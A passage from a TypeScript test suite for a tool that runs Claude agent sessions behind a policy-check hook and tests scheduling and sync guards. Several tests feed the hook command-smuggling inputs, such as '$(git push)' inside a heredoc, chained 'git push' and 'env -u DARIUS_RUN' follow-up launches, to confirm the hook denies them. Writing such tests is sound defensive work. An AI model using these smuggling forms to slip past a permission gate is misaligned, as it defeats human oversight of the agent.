  assert.equal(held.length, 1);
  assert.equal(held[0]?.run, run);
  assert.equal(held[0]?.who, "claude:sess-1");
  assert.match(JSON.stringify(held[0]?.questions), /hold pattern \/git push\//);

  const after = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook("date"));
  assert.equal(after.code, 2, "after a hold every Bash command is denied");
  assert.match(after.stdout, /is held/);
  assert.equal(linesOf(project, "run.held").length, 1, "run.held is appended once per run");
});

test("policy-check allows plain commands, other tools and the protocol; report mode denies write verbs", async () => {
  const project = "pc-report";
  const { policyFile, run } = seedRunningRun(project, "report");

  const date = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook("date"));
  assert.deepEqual([date.code, date.stdout], [0, ""]);
  const read = await runCli(
    policyCheckCommand,
    ["--policy", policyFile],
    JSON.stringify({ tool_name: "Read", tool_input: { file_path: "/etc/hostname" } }),
  );
  assert.deepEqual([read.code, read.stdout], [0, ""]);
  const complete = `darius run complete ${run} --project ${project} --outcome complete --findings-stdin <<'FINDINGS'\nwe should deploy and git push; rm -rf nothing\nFINDINGS`;
  const protocol = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook(complete));
  assert.deepEqual([protocol.code, protocol.stdout], [0, ""]);

  const rm = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook("cd /tmp && rm stale.txt"));
  assert.equal(rm.code, 2);
  assert.match(rm.stdout, /report mode denies write verbs/);
  assert.equal(linesOf(project, "run.held").length, 1);
});

test("policy-check passes a granted line as written and fails closed on a grant that is not one plain command", async () => {
  const project = "pc-grant";
  const { policyFile, run, cwd } = seedGrantedRun(project, "report", { grants: ["git push origin main"] });
  const granted = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook("git  push origin main", cwd));
  assert.deepEqual([granted.code, granted.stdout], [0, ""]);
  const chained = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook("git push origin main && date", cwd));
  assert.equal(chained.code, 2, "a chain holding the grant is held as before");
  assert.equal(linesOf(project, "run.held")[0]?.run, run);
  const other = "pc-grant-bad";
  const bad = seedRunningRun(other, "act");
  writeFileSync(bad.policyFile, JSON.stringify({ ...JSON.parse(readFileSync(bad.policyFile, "utf8")), grants: ["date && git push"] }));
  const refused = await runCli(policyCheckCommand, ["--policy", bad.policyFile], bashHook("date"));
  assert.equal(refused.code, 2);
  assert.match(refused.stdout, /grant \\"date && git push\\" is not one plain command/u);
});

test("policy-check: a granted line in another dir meets the hold list as before (0.47.1)", async () => {
  const project = "pc-grant-cwd";
  const { policyFile, run, cwd } = seedGrantedRun(project, "act", { grants: ["git push origin main"] });
  const other = join(SANDBOX, "pc-grant-cwd-other");
  mkdirSync(other, { recursive: true });
  const linked = join(SANDBOX, "pc-grant-cwd-link");
  symlinkSync(cwd, linked);
  const viaLink = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook("git push origin main", linked));
  assert.deepEqual([viaLink.code, viaLink.stdout], [0, ""], "a symlink to the run's dir is the run's dir");
  const elsewhere = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook("git push origin main", other));
  assert.equal(elsewhere.code, 2);
  assert.match(elsewhere.stdout, /the command matches the hold pattern \/git push\//u);
  assert.equal(linesOf(project, "run.held")[0]?.run, run, "held, as without the grant");
});

test("policy-check: a policy.json with grants edited after the start denies every call (0.47.1)", async () => {
  const project = "pc-grant-sha";
  const { policyFile, cwd } = seedGrantedRun(project, "act", { grants: ["git push origin main"] });
  const before = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook("date", cwd));
  assert.deepEqual([before.code, before.stdout], [0, ""]);
  const edited = { ...JSON.parse(readFileSync(policyFile, "utf8")), grants: ["git push origin main", "git push --force origin main"] };
  writeFileSync(policyFile, JSON.stringify(edited));
  for (const command of ["date", "git push origin main", "git push --force origin main"]) {
    const after = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook(command, cwd));
    assert.equal(after.code, 2, command);
    assert.match(after.stdout, /policy\.json changed since the run started/u, command);
  }
  const unsigned = "pc-grant-unsigned";
  const plain = seedRunningRun(unsigned, "act");
  writeFileSync(plain.policyFile, JSON.stringify({ ...JSON.parse(readFileSync(plain.policyFile, "utf8")), grants: ["date"], cwd }));
  const added = await runCli(policyCheckCommand, ["--policy", plain.policyFile], bashHook("date", cwd));
  assert.match(added.stdout, /policy\.json changed since the run started/u, "grants added to a run started without a sha");
  assert.equal(linesOf(unsigned, "run.held").length, 0);
});

test("policy-check: no run starts a follow-up, even with may Bash(darius *) (0.47.1)", async () => {
  assert.ok(HEARTBEAT_POLICY.may.includes("Bash(darius *)"));
  for (const gate of [undefined, "full"]) {
    const project = `pc-no-follow-up-${gate ?? "shell"}`;
    const { policyFile } = seedRunningRun(project, "act");
    if (gate !== undefined) writeFileSync(policyFile, JSON.stringify({ ...JSON.parse(readFileSync(policyFile, "utf8")), gate }));
    for (const command of ["darius run follow-up 01PARENT --approve 1", "env -u DARIUS_RUN darius run follow-up 01PARENT", "FOO=1 nohup darius run follow-up 01PARENT"]) {
      const result = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook(command));
      assert.equal(result.code, 2, command);
      assert.match(result.stdout, /a run never starts a follow-up; a person does, outside the run/u, command);
    }
    const list = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook("darius run list"));
    assert.deepEqual([list.code, list.stdout], [0, ""], "other darius verbs pass as before");
    assert.equal(linesOf(project, "run.held").length, 0, "a deny, not a hold");
  }
});

test("policy-check fails closed without a policy", async () => {
  const saved = process.env.DARIUS_RUN_POLICY;
  delete process.env.DARIUS_RUN_POLICY;
  try {
    const result = await runCli(policyCheckCommand, [], bashHook("date"));
    assert.equal(result.code, 2);
    assert.equal(JSON.parse(result.stdout).hookSpecificOutput.permissionDecision, "deny");
  } finally {
    if (saved !== undefined) process.env.DARIUS_RUN_POLICY = saved;
  }
});

test("isProtocolCommand accepts only this run's plain hold/complete forms", () => {
  const run = "01RUN";
  assert.equal(isProtocolCommand(`darius run hold ${run} --project p --question "may I push?"`, run), true);
  assert.equal(isProtocolCommand(`darius run hold OTHER --project p --question "x"`, run), false);
  assert.equal(isProtocolCommand(`darius run hold ${run} --question "x"; git push`, run), false);
  assert.equal(isProtocolCommand(`darius run hold ${run} --question "$(git push)"`, run), false);
  assert.equal(isProtocolCommand(`darius run complete ${run} --findings-stdin <<EOF\n$(git push)\nEOF`, run), false);
  assert.equal(isProtocolCommand(`darius run complete ${run} --findings-stdin <<'EOF'\nok\nEOF\ngit push`, run), false);
  assert.equal(isProtocolCommand(`darius run complete ${run} --findings-stdin <<'EOF'\nok\nEOF`, run), true);
  assert.ok(REPORT_MODE_WRITE_VERBS.length <= 8);
});

/** The installed darius in the protocol tests (0.66.0). */
function isOwnDarius(path: string): boolean {
  return path === "/opt/app/bin/darius";
}

test("isProtocolCommand reads quotes, takes the installed darius by its path, and only a quoted heredoc (0.66.0)", () => {
  const run = "01RUN";
  assert.equal(isProtocolCommand(`darius run hold ${run} --question "may I run a | b; c && (d) > e < f?"`, run), true, "operators in double quotes");
  assert.equal(isProtocolCommand(`darius run complete ${run} --outcome complete --note 'costs $5 (net); a|b \`x\`'`, run), true, "anything in single quotes");
  assert.equal(isProtocolCommand(`darius run hold ${run} --question "costs $5"`, run), false, "a $ in double quotes expands");
  assert.equal(isProtocolCommand(`darius run hold ${run} --question "x \\\\$5"`, run), false);
  assert.equal(isProtocolCommand(`darius run hold ${run} --question "x \\$5"`, run), true, "an escaped $ is text");
  assert.equal(isProtocolCommand(`darius run hold ${run} --question "a (b)" ; git push`, run), false);
  assert.equal(isProtocolCommand(`darius run hold ${run} --question "unclosed`, run), false);
  assert.equal(isProtocolCommand(`darius run hold ${run} --question 'a' && (git push)`, run), false);
  // An absolute path, only to the installed binary.
  assert.equal(isProtocolCommand(`/opt/app/bin/darius run hold ${run} --question x`, run, isOwnDarius), true);
  assert.equal(isProtocolCommand(`/opt/app/bin/darius run hold ${run} --question x`, run), false, "no check given: the bare word only");
  assert.equal(isProtocolCommand(`/tmp/darius run hold ${run} --question x`, run, isOwnDarius), false);
  assert.equal(isProtocolCommand(`/opt/app/bin/darius-x run hold ${run} --question x`, run, () => true), false);
  assert.equal(isProtocolCommand(`/opt/x/../app/bin/darius run hold ${run} --question x`, run, () => true), false);
  assert.equal(isProtocolCommand(`"/opt/app/bin/darius" run hold ${run} --question x`, run, () => true), false);
  assert.equal(isProtocolCommand(`cd /srv && /opt/app/bin/darius run complete ${run} --outcome complete`, run, isOwnDarius), true);
  // Heredocs: an unquoted delimiter only for run complete, only without substitution.
  assert.equal(isProtocolCommand(`darius run complete ${run} --findings-stdin <<'F'\nwe should deploy (now) | later; $HOME\nF`, run), true);
  assert.equal(isProtocolCommand(`darius run complete ${run} --findings-stdin << "F"\nx\nF`, run), true);
  assert.equal(isProtocolCommand(`darius run complete ${run} --findings-stdin <<F\nplain text\nF`, run), false, "an unquoted delimiter is never the protocol");
  assert.equal(isProtocolCommand(`darius run complete ${run} --findings-stdin <<F\n$(git push)\nF`, run), false);
  assert.equal(isProtocolCommand(`darius run complete ${run} --findings-stdin <<F\n\`git push\`\nF`, run), false);
  assert.equal(isProtocolCommand(`darius run complete ${run} --findings-stdin <<F\n$[x]\nF`, run), false);
  assert.equal(isProtocolCommand(`darius run hold ${run} --question x <<F\nbody\nF`, run), false, "run hold takes no heredoc");
  assert.equal(isProtocolCommand(`darius run complete ${run} --findings-stdin <<'EOF'\nok\nEOF\ngit push\nEOF`, run), false, "the body ends at the first delimiter");
  assert.equal(isProtocolCommand(`darius run complete ${run} --note "a << b" --findings-stdin <<'EOF'\nok\nEOF`, run), true);
});

test("installedDarius takes the hook's own binary path as written, and its current link form; no symlink, .. or relative path", () => {
  const dir = mkdtempSync(join(tmpdir(), "darius-bin-"));
  const own = join(dir, "app", "versions", "v0.66.0", "bin", "darius");
  mkdirSync(dirname(own), { recursive: true });
  writeFileSync(own, "#!/bin/sh\n");
  mkdirSync(join(dir, "tmp"));
  symlinkSync(own, join(dir, "tmp", "darius"));
  const check = installedDarius(own);
  assert.equal(check(own), true);
  assert.equal(check(join(dir, "app", "current", "bin", "darius")), true, "the current link form");
  assert.equal(check(join(dir, "tmp", "darius")), false, "a symlink to it is not resolved");
  assert.equal(check(`${join(dir, "app", "versions", "v0.66.0")}/../v0.66.0/bin/darius`), false, "a .. step");
  assert.equal(check("app/versions/v0.66.0/bin/darius"), false, "a relative path");
  const checkout = installedDarius("/srv/darius/bin/darius");
  assert.equal(checkout("/srv/darius/bin/darius"), true);
  assert.equal(checkout("/srv/current/bin/darius"), false, "a checkout has no current form");
  // Through the gate, with the real check.
  const run = "01RUN";
  assert.equal(isProtocolCommand(`${own} run hold ${run} --question x`, run, check), true);
  assert.equal(isProtocolCommand(`${join(dir, "tmp", "darius")} run hold ${run} --question x`, run, check), false);
  assert.equal(isProtocolCommand(`./darius run hold ${run} --question x`, run, () => true), false);
});

test("policy.json: on_hold is \"deny\" or absent; \"stop\", \"DENY\" or a non-string fails closed (0.66.0)", async () => {
  const project = "pc-on-hold-bad";
  const { policyFile } = seedRunningRun(project, "act");
  const policy = JSON.parse(readFileSync(policyFile, "utf8"));
  for (const value of ["stop", "DENY", true, 1, null]) {
    writeFileSync(policyFile, JSON.stringify({ ...policy, on_hold: value }));
    assert.throws(() => readRunPolicy(policyFile), /on_hold must be "deny" or absent/u, String(value));
    const denied = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook("date"));
    assert.equal(denied.code, 2, `${String(value)}: every call is denied`);
  }
});

test("policy-check reads real stdin in a child process and prints the deny decision", async () => {
  const project = "pc-child";
  const { policyFile } = seedRunningRun(project, "report");
  const script = join(SANDBOX, "policy-child.mjs");
  writeFileSync(
    script,
    [
      `import { parseArgs } from ${JSON.stringify(pathToFileURL(join(REPO, "src/cli/args.ts")).href)};`,
      `import { policyCheckCommand } from ${JSON.stringify(pathToFileURL(join(REPO, "src/cli/policy-check.ts")).href)};`,
      "process.exit(await policyCheckCommand.run(parseArgs(process.argv.slice(2))));",
    ].join("\n"),
  );
  const result = await new Promise<{ code: number | null; stdout: string }>((resolve, reject) => {
    const child = spawn(process.execPath, ["--no-warnings", script, "--policy", policyFile], {
      env: process.env,
      stdio: ["pipe", "pipe", "ignore"],
    });
    const out: Buffer[] = [];
    child.stdout.on("data", (chunk: Buffer) => out.push(chunk));
    child.on("error", reject);
    child.on("exit", (code) => resolve({ code, stdout: Buffer.concat(out).toString("utf8") }));
    child.stdin.end(bashHook("git push"));
  });
  assert.equal(result.code, 2);
  assert.equal(JSON.parse(result.stdout).hookSpecificOutput.permissionDecision, "deny");
  assert.equal(linesOf(project, "run.held").length, 1);
});

// --- working dir on another host ---------------------------------------------------

test("an imported ritual whose working dir is not on this host is skipped before a run starts", async () => {
  const project = "rd-elsewhere";
  const slug = seedRitual(project, { slug: "elsewhere", importedFrom: ".tracker/rituals/elsewhere/ritual.md" });
  appendLine(openProject(project), { who: "test", type: "import", source: "/nonexistent-darius-host/repo/.tracker" });

  const { report } = await runDueJson(project);
  const entry = ritualsOf(report).find((ritual) => ritual.slug === slug);
  assert.equal(entry?.action, "skipped", JSON.stringify(report));
  assert.equal(entry?.reason, "no-workdir");
  // No run.started: an open run here would block this ritual on every host.
  assert.equal(linesOf(project, "run.started").length, 0);
});

test("a mirrored copy is skipped as no-workdir even when its import path exists here (0.140.0)", async () => {
  const project = "rd-mirrored";
  const slug = seedRitual(project, { slug: "mirrored", importedFrom: ".tracker/rituals/mirrored/ritual.md" });
  const repo = join(SANDBOX, `${project}-repo`);
  mkdirSync(join(repo, ".tracker"), { recursive: true });
  appendLine(openProject(project), { who: "test", type: "import", source: join(repo, ".tracker") });
  markMirrored(openProject(project));

  const { report } = await runDueJson(project);
  const entry = ritualsOf(report).find((ritual) => ritual.slug === slug);
  assert.equal(entry?.action, "skipped", JSON.stringify(report));
  assert.equal(entry?.reason, "no-workdir");
  assert.match(entry?.detail ?? "", /mirrored copy on this host/u);
  assert.equal(linesOf(project, "run.started").length, 0);
});

/** A linked checkout of `project` whose `.darius.toml` carries `marker`. */
function linkedCheckout(project: string, marker: string): string {
  const dir = join(SANDBOX, `${project}-checkout`);
  mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, ".darius.toml"), `project = "${project}"\n${marker}`);
  writeLink(project, dir);
  return dir;
}

test("a ritual of a linked project runs claude in the checkout", async () => {
  const project = "rd-linked";
  const dir = linkedCheckout(project, "");
  seedRitual(project);
  process.env.FAKE_CLAUDE_MODE = "complete";
  const { code, report } = await runDueJson(project);
  assert.equal(code, 0, JSON.stringify(report));
  const run = ritualsOf(report)[0]?.run ?? "";
  assert.equal(fakeEnv(run).get("PWD"), dir);
});

test("a mode above the checkout's max_mode is skipped as policy-capped, before a run starts, and reported", async () => {
  const project = "rd-capped";
  linkedCheckout(project, 'max_mode = "report"\n');
  seedRitual(project, { policy: { ...HEARTBEAT_POLICY, mode: "act" } });
  const { code, report } = await runDueJson(project);
  assert.equal(code, 0);
  const entry = ritualsOf(report)[0];
  assert.equal(entry?.reason, "policy-capped", JSON.stringify(report));
  assert.match(entry?.detail ?? "", /mode act is above max_mode = "report"/u);
  assert.equal(linesOf(project, "run.started").length, 0);
  const text = formatReport({ ok: true, date: "d", host: "h", dryRun: false, projects: [{ project, syncBefore: "", syncAfter: "", rituals: [{ slug: "heartbeat", action: "skipped", reason: "policy-capped", detail: entry?.detail ?? "" }] }], errors: [] } satisfies BatchReport);
  assert.match(text.join("\n"), /heartbeat: skipped, policy-capped/u);

  const dry = await runDueJson(project, ["--dry-run"]);
  assert.equal(ritualsOf(dry.report)[0]?.reason, "policy-capped");
});

// --- v3 marker: reconcile, schedule, skips (0.54.0) -------------------------------------------

/** A v3 checkout of `project` with one ritual `daily` at 07:00 UTC from 2026-10-02, linked on this host. */
function v3Checkout(project: string, opts: { skill?: boolean; git?: boolean; extra?: string } = {}): string {
  const dir = join(SANDBOX, `${project}-checkout`);
  mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, ".darius.toml"), v3Marker(project, opts.extra ?? ""));
  if (opts.skill !== false) {
    mkdirSync(join(dir, ".claude", "skills", "daily"), { recursive: true });
    writeFileSync(join(dir, ".claude", "skills", "daily", "SKILL.md"), "---\nname: daily\ndescription: daily\n---\nDo it.\n");
  }
  if (opts.git === true) {
    initRepo(dir);
    commitAll(dir, "init");
  }
  openProject(project, { create: true });
  writeLink(project, dir);
  return dir;
}

function v3Marker(project: string, extra: string): string {
  return [
    "v = 3",
    `project = "${project}"`,
    'max_mode = "act"',
    'tz = "UTC"',
    "",
    "[rituals.daily]",
    'title = "Daily"',
    'cadence = "1d"',
    'from = "2026-10-02"',
    'at = "07:00"',
    'skill = "daily"',
    'mode = "report"',
    'may = ["Bash(date)"]',
    'timeout = "30m"',
    extra,
    "",
  ].join("\n");
}

const BEFORE_AT = new Date("2026-10-02T06:50:00.000Z");
const AFTER_AT = new Date("2026-10-02T07:05:00.000Z");

async function batchAt(project: string, clock: Date, extra: Partial<RunDueOptions> = {}): Promise<{ code: number; report: RunDueJson & BatchReport }> {
  const { report } = await runDue({ projects: [project], isDryRun: false, who: "timer", timeoutMs: 20 * 60_000, clock, ...extra });
  return { code: runDueExitCode(report), report: { ...report, ...JSON.parse(JSON.stringify(report)) } };
}

test("a v3 checkout runs its ritual at `at`, not before; the run uses the mirror", async () => {
  const project = "rd-v3-at";
  v3Checkout(project);
  process.env.FAKE_CLAUDE_MODE = "complete";
  const early = await batchAt(project, BEFORE_AT);
  assert.equal(early.code, 0, JSON.stringify(early.report));
  assert.deepEqual(ritualsOf(early.report), [], "not due before 07:00");
  assert.equal(openProject(project).readItem<Ritual>("ritual", "daily")?.header.source, "repo", "reconcile ran first");
  const dry = await batchAt(project, AFTER_AT, { isDryRun: true });
  assert.equal(ritualsOf(dry.report)[0]?.action, "would-start");
  assert.equal(linesOf(project, "run.started").length, 0);
  const late = await batchAt(project, AFTER_AT);
  assert.equal(late.code, 0, JSON.stringify(late.report));
  assert.equal(ritualsOf(late.report)[0]?.end, "complete", JSON.stringify(late.report));
  assert.equal(linesOf(project, "run.started").length, 1);
});

test("the ritual's timeout from git sets the lease TTL, not the unit's --timeout", async () => {
  const project = "rd-v3-timeout";
  v3Checkout(project);
  process.env.FAKE_CLAUDE_MODE = "complete";
  const leaseFile = join(openProject(project).root, "leases", "ritual-daily.lock");
  process.env.FAKE_LEASE_FILE = leaseFile;
  try {
    const started = Date.now();
    const { report } = await batchAt(project, AFTER_AT);
    const run = ritualsOf(report)[0]?.run ?? "";
    const lease = JSON.parse(readFileSync(join(FAKE_LOG, run, "lease"), "utf8"));
    const ttlMin = (Date.parse(lease.expires) - started) / 60_000;
    assert.ok(ttlMin > 34.9 && ttlMin < 35.5, `30m from git plus 5m, not 20m plus 5m: ${String(ttlMin)}`);
  } finally {
    delete process.env.FAKE_LEASE_FILE;
  }
});

test("a dirty .darius.toml skips unattended as marker-dirty and fails the batch, and is not reconciled; by hand it warns and runs the store's definition", { skip: NO_GIT }, async () => {
  const project = "rd-v3-dirty";
  const dir = v3Checkout(project, { git: true });
  process.env.FAKE_CLAUDE_MODE = "complete";
  await batchAt(project, BEFORE_AT);
  dirtyFile(dir, ".darius.toml");
  const timer = await batchAt(project, AFTER_AT);
  const entry = ritualsOf(timer.report)[0];
  assert.deepEqual([entry?.action, entry?.reason], ["skipped", "marker-dirty"], JSON.stringify(timer.report));
  assert.equal(timer.code, 1);
  assert.equal(linesOf(project, "run.started").length, 0);
  const held = timer.report.projects[0]?.markerHeld;
  assert.match(held?.line ?? "", /^\.darius\.toml of rd-v3-dirty at [0-9a-f]{12} has uncommitted changes, so it is not reconciled/u, JSON.stringify(timer.report));
  assert.equal(openProject(project).readItem<Ritual>("ritual", "daily")?.header.def_dirty, false, "the mirror stays at the committed marker");
  assert.ok(formatReport(timer.report, "digest").includes(`! ${held?.line ?? ""}`));
  const hand = await batchAt(project, AFTER_AT, { only: "daily", now: {} });
  const ran = ritualsOf(hand.report)[0];
  assert.equal(ran?.end, "complete", JSON.stringify(hand.report));
  assert.ok((ran?.warnings ?? []).some((warning) => /\.darius\.toml has uncommitted changes, which are not reconciled: this run uses the store's definition/u.test(warning)), JSON.stringify(ran));
});

// --- cross-host guards (0.126.0) ---------------------------------------------------------------

/** A host config for an injected batch: this host's id, no remote, `[run] behind` as given. */
function hostConfig(behind: Config["run"]["behind"]): Config {
  return { host: hostId(), notify: { webhook: "" }, runner: { claude: "" }, setup: { units: SETUP_UNITS }, run: { sandbox: "off", sandboxFrom: "key", behind }, box: { sshAgent: false }, sync: { mirror: false, mirrorExclude: [] } };
}

function gitIn(dir: string, args: readonly string[]): void {
  const env = { ...process.env, GIT_CONFIG_GLOBAL: "/dev/null", GIT_CONFIG_NOSYSTEM: "1" };
  const result = spawnSync("git", ["-c", "user.name=darius-test", "-c", "user.email=test@example.com", "-c", "commit.gpgsign=false", ...args], { cwd: dir, env, encoding: "utf8" });
  if (result.status !== 0) throw new Error(`git ${args.join(" ")}: ${result.stderr}`);
}

/** Gives the v3 checkout `dir` an upstream, then puts one commit there that `dir` does not have. */
function behindByOne(dir: string, project: string): void {
  const bare = join(SANDBOX, `${project}-upstream.git`);
  const other = join(SANDBOX, `${project}-other`);
  gitIn(SANDBOX, ["init", "--quiet", "--bare", "--initial-branch=main", bare]);
  gitIn(dir, ["remote", "add", "origin", bare]);
  gitIn(dir, ["push", "--quiet", "--set-upstream", "origin", "main"]);
  gitIn(SANDBOX, ["clone", "--quiet", bare, other]);
  writeFileSync(join(other, "NEWS.md"), "upstream moved\n");
  gitIn(other, ["add", "--all"]);
  gitIn(other, ["commit", "--quiet", "--message", "upstream moved"]);
  gitIn(other, ["push", "--quiet", "origin", "main"]);
}

test("a sync refused for the compat floor skips the timer's due rituals as darius-outdated; by hand the run goes on with a warning", async () => {
  const project = "rd-outdated";
  seedRitual(project);
  const s3 = memoryS3();
  s3.objects.set(`${project}/compat.json`, JSON.stringify({ v: 1, compat: 99, min_version: "9.0.0", host: "host-z", at: "2026-11-09T00:00:00.000Z" }));
  const inject = { cfg: hostConfig("warn"), s3 };
  const { report } = await runDue({ projects: [project], isDryRun: false, who: "timer", timeoutMs: 20 * 60_000, inject });
  const entry = report.projects[0]?.rituals[0];
  assert.equal(report.projects[0]?.syncBefore, "darius-outdated", JSON.stringify(report));
  assert.deepEqual([entry?.action, entry?.reason], ["skipped", "darius-outdated"]);
  assert.match(entry?.detail ?? "", /needs darius 9\.0\.0 or newer .*Update it: darius update$/u);
  assert.equal(runDueExitCode(report), 1, "a failing skip: the host must update");
  assert.equal(linesOf(project, "run.started").length, 0);
  assert.equal([...s3.objects.keys()].filter((key) => key !== `${project}/compat.json` && !key.startsWith("_global/")).length, 0, "nothing reached the bucket");
  assert.match(formatReport(report).join("\n"), /heartbeat: skipped, darius-outdated, rd-outdated: the bucket needs darius 9\.0\.0/u);
  const projectEntry = report.projects[0];
  assert.ok(projectEntry !== undefined);
  assert.equal(skipAlerts(projectEntry, report)[0]?.body.includes("9.0.0"), true, "the alert carries darius's own line");

  process.env.FAKE_CLAUDE_MODE = "complete";
  const hand = await runDue({ projects: [project], only: "heartbeat", now: {}, isDryRun: false, who: "op", timeoutMs: 20 * 60_000, inject });
  const ran = hand.report.projects[0]?.rituals[0];
  assert.equal(ran?.end, "complete", JSON.stringify(hand.report));
  assert.ok((ran?.warnings ?? []).some((warning) => /does not sync.*this run's lines stay on this host/u.test(warning)), JSON.stringify(ran));
  assert.equal(hand.report.projects[0]?.syncAfter, "darius-outdated");
});

test("a checkout behind its upstream: refuse skips as checkout-behind, warn runs and says so; a dry run never fetches", { skip: NO_GIT }, async () => {
  const project = "rd-behind";
  const dir = v3Checkout(project, { git: true });
  behindByOne(dir, project);
  process.env.FAKE_CLAUDE_MODE = "complete";
  // Reconcile first; nothing is due before `at`, so nothing asks for the check.
  const early = await batchAt(project, BEFORE_AT, { inject: { cfg: hostConfig("refuse"), s3: null } });
  assert.equal(early.report.projects[0]?.behind, undefined, "no due ritual: no fetch");

  const dry = await batchAt(project, AFTER_AT, { isDryRun: true, inject: { cfg: hostConfig("refuse"), s3: null } });
  assert.equal(ritualsOf(dry.report)[0]?.action, "would-start");
  assert.equal(dry.report.projects[0]?.behind, undefined, "a dry run writes nothing, a fetch included");

  const refused = await batchAt(project, AFTER_AT, { inject: { cfg: hostConfig("refuse"), s3: null } });
  const entry = ritualsOf(refused.report)[0];
  assert.deepEqual([entry?.action, entry?.reason], ["skipped", "checkout-behind"], JSON.stringify(refused.report));
  assert.match(entry?.detail ?? "", /^checkout of rd-behind is 1 commit behind origin\/main: pull it, or set \[run\] behind = "warn"$/u);
  assert.equal(refused.code, 1);
  assert.equal(linesOf(project, "run.started").length, 0);
  assert.deepEqual(refused.report.projects[0]?.behind, { checkout: dir, upstream: "origin/main", commits: 1, ahead: 0 });
  const text = formatReport(refused.report).join("\n");
  assert.equal(text.match(/1 commit behind/gu)?.length, 1, `one line, not two: ${text}`);
  assert.deepEqual(readBehindRecord(openProject(project))?.check, { state: "checked", upstream: "origin/main", behind: 1, ahead: 0 });

  const warned = await batchAt(project, AFTER_AT, { inject: { cfg: hostConfig("warn"), s3: null } });
  assert.equal(ritualsOf(warned.report)[0]?.end, "complete", JSON.stringify(warned.report));
  assert.equal(warned.code, 0);
  assert.ok(formatReport(warned.report, "news").includes("! checkout of rd-behind is 1 commit behind origin/main"));
  assert.equal(existsSync(join(dir, "NEWS.md")), false, "darius never pulls: the upstream's file is not in the work tree");
});

// --- reconcile held while the sync pulled nothing (0.129.0) -----------------------------------

/** A bucket whose list fails as a network error: the sync pulls nothing and ends "offline", while the ritual lease still works. */
function listOfflineS3(): MemoryS3 {
  return { ...memoryS3(), list: throwOffline };
}

const EXTRA_RITUAL = ["", "[rituals.extra]", 'title = "Extra"', 'cadence = "1d"', 'from = "2026-10-02"', 'at = "07:00"', 'skill = "daily"', 'mode = "report"', 'may = ["Bash(date)"]'].join("\n");

test("an offline sync holds the reconcile: a store ritual the marker lacks is not retired and waits, the shared one runs; the next working sync reconciles", { skip: NO_GIT }, async () => {
  const project = "rd-offline-hold";
  const dir = v3Checkout(project, { git: true, extra: EXTRA_RITUAL });
  process.env.FAKE_CLAUDE_MODE = "complete";
  const adopted = await batchAt(project, BEFORE_AT, { inject: { cfg: hostConfig("warn"), s3: memoryS3() } });
  assert.equal(adopted.report.projects[0]?.syncBefore, "ok", JSON.stringify(adopted.report));
  assert.deepEqual(openProject(project).listItems("ritual").toSorted(), ["daily", "extra"]);

  writeFileSync(join(dir, ".darius.toml"), v3Marker(project, ""));
  commitAll(dir, "drop extra");
  const held = await batchAt(project, AFTER_AT, { inject: { cfg: hostConfig("warn"), s3: listOfflineS3() } });
  const entry = held.report.projects[0];
  assert.equal(entry?.syncBefore, "offline", JSON.stringify(held.report));
  assert.equal(entry?.reconcile, "held");
  assert.equal(ritualLifecycle(readLedger(openProject(project)), "extra"), "active", "not retired while another host's marker cannot be ruled out");
  const bySlug = new Map((entry?.rituals ?? []).map((ritual) => [ritual.slug, ritual]));
  assert.equal(bySlug.get("daily")?.end, "complete", JSON.stringify(entry));
  assert.deepEqual([bySlug.get("extra")?.action, bySlug.get("extra")?.reason], ["skipped", "not-in-marker"], JSON.stringify(entry));
  const line = "! rd-offline-hold: reconcile skipped: the bucket is unreachable, so another host's newer marker cannot be ruled out";
  assert.ok(formatReport(held.report, "digest").includes(line), formatReport(held.report, "digest").join("\n"));
  assert.equal(linesOf(project, "ritual.defined").filter((defined) => defined.at === AFTER_AT.toISOString()).length, 0, "nothing written");

  const next = await batchAt(project, new Date("2026-10-02T07:20:00.000Z"), { inject: { cfg: hostConfig("warn"), s3: memoryS3() } });
  assert.equal(next.report.projects[0]?.syncBefore, "ok");
  assert.equal(next.report.projects[0]?.reconcile, undefined);
  assert.equal(ritualLifecycle(readLedger(openProject(project)), "extra"), "retired", "a working sync reconciles as before");
});

test("a lease-held sync and no remote reconcile as before", { skip: NO_GIT }, async () => {
  const project = "rd-offline-none";
  const dir = v3Checkout(project, { git: true, extra: EXTRA_RITUAL });
  await batchAt(project, BEFORE_AT);
  writeFileSync(join(dir, ".darius.toml"), v3Marker(project, ""));
  commitAll(dir, "drop extra");
  // Another host holds the project lease: the chunks were pulled before the lease was tried.
  const s3 = memoryS3();
  s3.objects.set(`${project}/lease.json`, JSON.stringify({ holder: "host-z:9", host: "host-z", pid: 9, expires: "2999-01-01T00:00:00.000Z" }));
  const leased = await batchAt(project, BEFORE_AT, { inject: { cfg: hostConfig("warn"), s3 } });
  assert.equal(leased.report.projects[0]?.syncBefore, "lease-held", JSON.stringify(leased.report));
  assert.equal(leased.report.projects[0]?.reconcile, undefined);
  assert.equal(ritualLifecycle(readLedger(openProject(project)), "extra"), "retired");

  const other = "rd-offline-none-2";
  const otherDir = v3Checkout(other, { git: true, extra: EXTRA_RITUAL });
  await batchAt(other, BEFORE_AT);
  writeFileSync(join(otherDir, ".darius.toml"), v3Marker(other, ""));
  commitAll(otherDir, "drop extra");
  const { report } = await batchAt(other, BEFORE_AT);
  assert.equal(report.projects[0]?.syncBefore, "no-remote");
  assert.equal(report.projects[0]?.reconcile, undefined);
  assert.equal(ritualLifecycle(readLedger(openProject(other)), "extra"), "retired");
});

test("a checkout with no upstream is recorded as unchecked and never blocks, also with refuse", { skip: NO_GIT }, async () => {
  const project = "rd-behind-none";
  v3Checkout(project, { git: true });
  process.env.FAKE_CLAUDE_MODE = "complete";
  const { code, report } = await batchAt(project, AFTER_AT, { inject: { cfg: hostConfig("refuse"), s3: null } });
  assert.equal(ritualsOf(report)[0]?.end, "complete", JSON.stringify(report));
  assert.equal(code, 0);
